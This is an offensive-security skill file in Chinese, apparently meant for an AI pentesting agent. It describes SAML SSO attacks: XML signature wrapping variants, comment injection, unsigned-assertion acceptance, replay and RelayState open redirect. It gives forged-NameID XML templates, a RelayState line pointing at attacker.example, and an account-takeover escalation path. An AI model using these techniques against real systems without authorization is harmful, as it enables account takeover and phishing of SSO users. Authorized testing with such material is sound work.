---
name: saml-sso-assertion-attacks
description: |
  SAML 2.0 单点登录断言攻击方法学与决策树。覆盖 XML 签名包装（XSW 四变种：Signature 粘在 Assertion 内/外/响应/复制 Assertion）、
  注释注入（XPath 注释遮蔽覆盖原属性）、RelayState CSRF、接受未签名断言、x.x 命名空间欺骗、
  Assertion 重放（InResponseTo 未校）、签名算法弱（RSA-SHA1 降级 / 共享密钥）、
  Audience/Recipient 不校、IdP-initiated SSO 滥用。触发场景：目标企业 SSO 用 SAML 登录（Okta/ADFS/Shibboleth/OneLogin/SSO 门户）、
  看到 SAMLResponse 参数、SAMLResponse 在 base64 XML、签名验证逻辑自实现、Assertion 与 Signature 顺序可疑、
  RelayState 可控、IdP-initiated 流程、CTF SAML lab、签名库版本旧（xmltooling/OpenSAML）时使用。关键词：
  SAML、SAMLResponse、XSW、XML Signature Wrapping、RelayState、Assertion、SAML SSO、IdP-initiated、
  注释注入（XPath 注释遮蔽覆盖原属性）。
---

# SKILL: SAML SSO Assertion Attacks — 断言伪造与签名包装

你处理的是"目标用 SAML 2.0 SSO 登录，断言（Assertion）的签名验证逻辑与断言消费逻辑分离，让你能伪造或包装 Assertion 冒充任意用户登录"。

**核心原则**：SAML 漏洞的根因几乎都是"**签名验证的对象 ≠ 断言消费的对象**"——即代码验了一段 XML 签名，但消费的是另一段（被攻击者篡改/包装的）Assertion。先判定 SP（Service Provider）用哪个库（xmltooling/OpenSAML/自实现）与签名校验位置，再选 XSW 变种。

---

## 0. QUICK START 第一发

抓一次合法的 SAMLResponse（自己账号正常 SSO 登录拿到的 base64 XML），用 SAML Raider（Burp 扩展）篡改 `NameID` 改成 victim@example.com，再选不同 XSW 变种重发：

```
POST /saml/acs HTTP/1.1
...
SAMLResponse=<base64 of tampered XML>&RelayState=...
```

**判定**：若有任意变种篡改 NameID 后仍登录成功（成为 victim）→ **XSW 漏洞**。

---

## 1. 攻击决策树

```
SP 签名校验？
├─ 接受未签名 Assertion → 直接篡改 NameID 重发（最简单）
├─ 验签名但消费分离 → XSW（签名包装）四变种
│   XSW1：签了原 Assertion，复制一份被改的 Assertion 粘在 Response 根下（消费器取第一个）
│   XSW2：Signature 移到 Response 根，原 Assertion 被改（消费器认 Signature 父节点）
│   XSW3：复制 Assertion 粘在 Response 外层包装，签名仍指原
│   XSW4：Signature 包装在 Assertion 内
├─ 签名包含整个 Response（不是仅 Assertion）→ XSW 难，转打注释注入/重放
├─ InResponseTo / Destination 不校 → Assertion 重放（偷他人 SAMLResponse 重发）
├─ Audience / Recipient 不校 → 跨 SP 重放
├─ RelayState 可控 → 登录后开放重定向（配钓鱼）
└─ 签名算法弱（RSA-SHA1）→ 降级/hash 冲突（理论，少见）
```

## 2. XSW 四变种详解

### XSW1：复制 Assertion 在 Response 根（最经典）

```xml
<Response>
  <Assertion id="ORIGINAL">...签名覆盖原内容...
    <Signature>...</Signature>
  </Assertion>
  <Assertion id="EVIL">                  ← 攻击者注入，NameID=victim
    ...无签名...
  </Assertion>
</Response>
```
- 签名校验器验 ORIGINAL 上的签名 → 通过
- 断言消费器遍历取第一个/最后一个 Assertion → 取到 EVIL
- 病根：消费器没校"被消费的 Assertion == 被签名的 Assertion"

### XSW2：Signature 移出 Assertion

```xml
<Response>
  <Assertion id="ORIGINAL">              ← NameID 改成 victim
    ...
  </Assertion>
  <Signature>
    <Reference URI="#ORIGINAL"/>         ← 签名仍指 ORIGINAL，验签通过
  </Signature>
</Response>
```

### XSW3：外层包装

```xml
<Response>
  < Assertion wrapper id="EVIL">
    <Assertion id="ORIGINAL">...签名...
      <Signature>...</Signature>
    </Assertion>
  </ wrapper>
</Response>
```
消费器取最外层 → 取 EVIL。

### XSW4：Signature 在 Assertion 内变形

```xml
<Assertion id="EVIL">
  <NameID>victim</NameID>
  <Signature>
    <Reference URI="#ORIGINAL"/>         ← 引用不存在的 ORIGINAL 但验签松
  </Signature>
</Assertion>
```

**工具操作**：SAML Raider / SAMLExtractor 自动生成 4 变种，逐个重发。

## 3. 注释注入（XPath/XSLT 注释遮蔽）

```xml
<Response>
  <Assertion>
    <NameID>attacker@example.com<!--</NameID><NameID>victim@example.com--></NameID>
    ...
```
若 SP 用 `//NameID/text()` 或某些 XPath 取值，注释遮蔽后取到 victim。

```xml
<Subject><!-- comment --><NameID>victim</NameID></Subject>
```
注释可重组 XML 结构让消费器误读。

## 4. RelayState CSRF / 开放重定向

RelayState 是 SP 完成 SSO 后跳转的 URL/state：
- 若 SP 直接重定向到 RelayState 值 → **开放重定向**（钓鱼放大）
- 配合 OAuth 类钓鱼：把受害者 SSO 登录后的 RelayState 指向 attacker

```
RelayState=https://attacker.example/phish
```

## 5. 接受未签名断言

SP 配置不要求签名（`WantSignedAssertions=false`）→ 直接改 NameID 重发：
```xml
<Response>
  <Assertion>
    <NameID>admin@target.com</NameID>
    ...无 Signature...
  </Assertion>
</Response>
```
最简单的 SAML 漏洞，先测。

## 6. Assertion 重放

偷到他人 SAMLResponse（中间人/日志/ Referer）后：
- SP 不校 `InResponseTo`（与请求 ID 绑定）→ 重放成功
- SP 不校 `NotOnOrAfter` / `NotBefore` → 永久有效
- SP 不校 `Recipient`（应该是 SP 自己 ACS URL）→ 跨 SP 重放

## 7. IdP-initiated SSO 滥用

IdP-initiated 流程（无 SP 主动发起）允许任意时刻 IdP 推 Assertion 给 SP：
- 若 SP 接受 IdP-initiated 且不校 RequestID/InResponseTo → 用任意 IdP 账号伪造 Assertion 投递
- 认证后账号绑定不严 → 绑定到目标 SP 现有账号

## 8. 签名算法/密钥弱点

- RSA-SHA1 → SHA1 弱（理论攻击，实战少）
- 共享签名密钥泄露（IdP 元数据含公钥，私钥泄露即可签任意）
- SP 元数据未校 IdP 签名 → 自签 IdP 元数据注入

## 9. 升级路径

```
确认 SAML 缺陷
├─ XSW 任一变种 → 伪造 NameID 登录任意账号 → 账号接管
├─ 未签名接受 → 直接改 NameID
├─ RelayState 开放重定向 → 钓鱼放大
├─ Assertion 重放 → 偷他人 Assertion 复用
├─ IdP-initiated 滥用 → 跨账号投递
└─ 账号接管后 → 调业务 API（业务越权）/ 配 OAuth/SSO 横向
```

---

## 必须避免的坑

1. **签名验的对象 ≠ 消费的对象是根因**——所有 XSW 都源于此，判定时先问"SP 验签了哪一段 XML，消费了哪一段"。
2. **SAML 库版本旧必测 XSW**——xmltooling <1.5.6 / OpenSAML <2.6.1 / OneLogin SDK 历史多 XSW CVE。
3. **自实现 SAML 解析最危险**——手写 XML 签名验证几乎必然漏 XSW（xpath 取值 + 验签分离）。
4. **签名覆盖 Response 不代表覆盖 Assertion**——部分 SP 验 Response 签名但消费 Assertion，仍可 XSW。
5. **RelayState 不止 CSRF**——登录后开放重定向用它，配钓鱼链巨放大，别忽略。
6. **未签名断言先测**——配置错误比 XSW 更常见，且更简单可证。
7. **InResponseTo/Audience/Recipient 是重放防线**——三项全不校才能重放，逐项测。

## Reference 文件使用指南

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| 4 XSW 变种完整 XML 样例 + SAML Raider 操作步骤 | `references/xsw-variants.md` | 决定跑 XSW 前看完整 payload |
| 重放/RelayState/IdP-initiated 与各 SP 实现 case | `references/replay-and-relay.md` | XSW 不可行，转打重放或 RelayState |

## 与其他 skill 的关系

- 账号接管后调业务 API → 业务越权 / `jwt-oauth-token-attacks`（若业务用 JWT）
- RelayState 开放重定向配 OAuth 钓鱼 → `oauth-oidc-misconfiguration`
- XML 主题与 XXE 相关但 SAML 多禁外部实体 → `xxe-xml-external-entity`（解析器层面）
- 全方法学路由 → `pentest-playbook`
